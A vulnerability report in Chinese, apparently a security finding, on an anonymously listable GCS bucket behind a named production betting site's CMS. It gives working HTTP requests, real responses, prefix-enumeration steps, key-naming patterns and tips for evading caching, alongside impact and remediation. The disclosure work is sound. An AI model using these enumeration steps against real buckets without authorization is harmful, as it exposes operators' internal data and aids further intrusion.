# GCS 桶匿名 ListBucket —— 前端 CMS 数据源全量枚举（cms-ui-data-prd.sahara.editec-online.com）

## 摘要
目标站 SPA 的 CMS 数据源是一个 GCS 桶，主机名与桶名同名（bucket-as-hostname），
桶 ACL 授予 allUsers list+get。匿名 `GET /` 直接返回 S3 风格 `ListBucketResult`，
首屏 1000 个 Key、424,743 字节 XML、`IsTruncated=true` + `NextMarker` 可无限翻页。
用 `delimiter=/` 按国家码前缀可枚举各国站点的全部 CMS 对象目录，配合对象匿名读
可完整还原各国家站的运营配置与内部链接。

## 入口
```
https://cms-ui-data-prd.sahara.editec-online.com/
```
该域名由目标站首页 `main.<hash>.esm.js` 里的 `cmsApiEndpoint` 字段直接引用（前端硬编码）。

## 前置条件
- 无需任何凭据 / Token / Cookie。
- 前端构建产物中能 grep 到该 CMS 端点（也可从 HAR、静态资源 URL 反解）。
- 只读 GET。

## 实测请求 / 响应

### 1) 桶根：匿名 ListBucket
```
GET / HTTP/2
Host: cms-ui-data-prd.sahara.editec-online.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
```
```
HTTP/2 200
content-type: application/xml; charset=UTF-8
content-length: 424743
server: cloudflare
cf-cache-status: HIT
x-goog-metageneration: 87
```
```xml
<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>cms-ui-data-prd.sahara.editec-online.com</Name>
  <Prefix></Prefix><Marker></Marker>
  <NextMarker>AO/casino-game-providers/653a63c5a0da85227feb3faa/desktop/pt</NextMarker>
  <IsTruncated>true</IsTruncated>
  <Contents><Key>AO/banners/4159/desktop/en</Key><Generation>1785496886616846</Generation>...
```

### 2) 前缀枚举：按国家码看目录结构
```
GET /?prefix=NA/&delimiter=/&max-keys=100 HTTP/2
Host: cms-ui-data-prd.sahara.editec-online.com
```
返回 18 个 CommonPrefixes：
```
NA/banners/            NA/bottom-bar-menus/   NA/burger-menus/
NA/casino-categories/  NA/casino-game-providers/ NA/casino-games/
NA/feature-configs/    NA/help-menus/         NA/information-menus/
NA/layouts/            NA/pages/              NA/payments/
NA/promotions/         NA/smart-banners/      NA/sports/
NA/static-blocks/      NA/top-bar-menus/      NA/user-menus/
```
国家码在根级 NextMarker 里就给出来了（AO/…），把 `NA` 换成 `AO/NG/KE/TZ/…` 逐个枚举即可。

### 3) 对象匿名读
```
GET /NA/user-menus/desktop/en HTTP/2
Host: cms-ui-data-prd.sahara.editec-online.com
```
```
HTTP/2 200
content-type: application/json
content-length: 706
```
```json
[{"targetUri":"/profile/rewards-hub","title":"Rewards Hub"},
 {"targetUri":"/profile/bonuses","title":"Bonuses"},
 {"targetUri":"/profile/freebets","title":"Free Bets"},
 {"targetUri":"/profile/free-spins","title":"Free Flight"}]
```

## 键名规律（可直接拼，不必先 list）
```
<国家码>/<对象类型>/[<数字ID|slug>/]desktop|mobile/<语言>
例：NA/banners/4159/desktop/en
    NA/user-menus/desktop/en
    NA/payments/<provider>/desktop/en
```

## 判据
- 成立：200 + `application/xml` + `<ListBucketResult>` + 真实 `<NextMarker>` 且能翻页；
  再对随机键取一次，返回 `<Code>NoSuchKey</Code>` 排除 catch-all 假阳性。
- 不成立：`AccessDenied`（桶私有）、`NoSuchBucket`（桶名/区域错）、返回站点 HTML 首页
  （该主机只是 CDN 回落，不是桶前端）。

## 常见失败原因
- 走系统代理：XML 被改写/截断 → 一律 `--noproxy '*'` 复测。
- Cloudflare 前置：`cache-control: max-age=10`，短时间重复翻页会命中同一页 → 换随机 query 或等 10s。
- 只用了 `?list-type=2`：该桶走 XML v1 语义，用 `marker=`/`prefix=`/`delimiter=`，翻页看 `NextMarker`。

## 影响
- 泄露：各国站点菜单拓扑、页面 ID、布局、推广位、支付渠道清单、内部 `targetUri` 路由。
- 只读，未见写权限；但对象键清单本身是找敏感对象（配置/导出/密钥/备份）的高价值字典。
- 定级 medium：运营情报 + 内部信息架构外泄，不含直接凭据。

## 修复
- 桶 IAM 去掉 `allUsers` 的 `storage.objects.list`；仅保留对象级 `get` 或改为带签名的 CDN。
- 若必须公开读，用 CDN + 预签名/私有源站，禁止桶根可列举。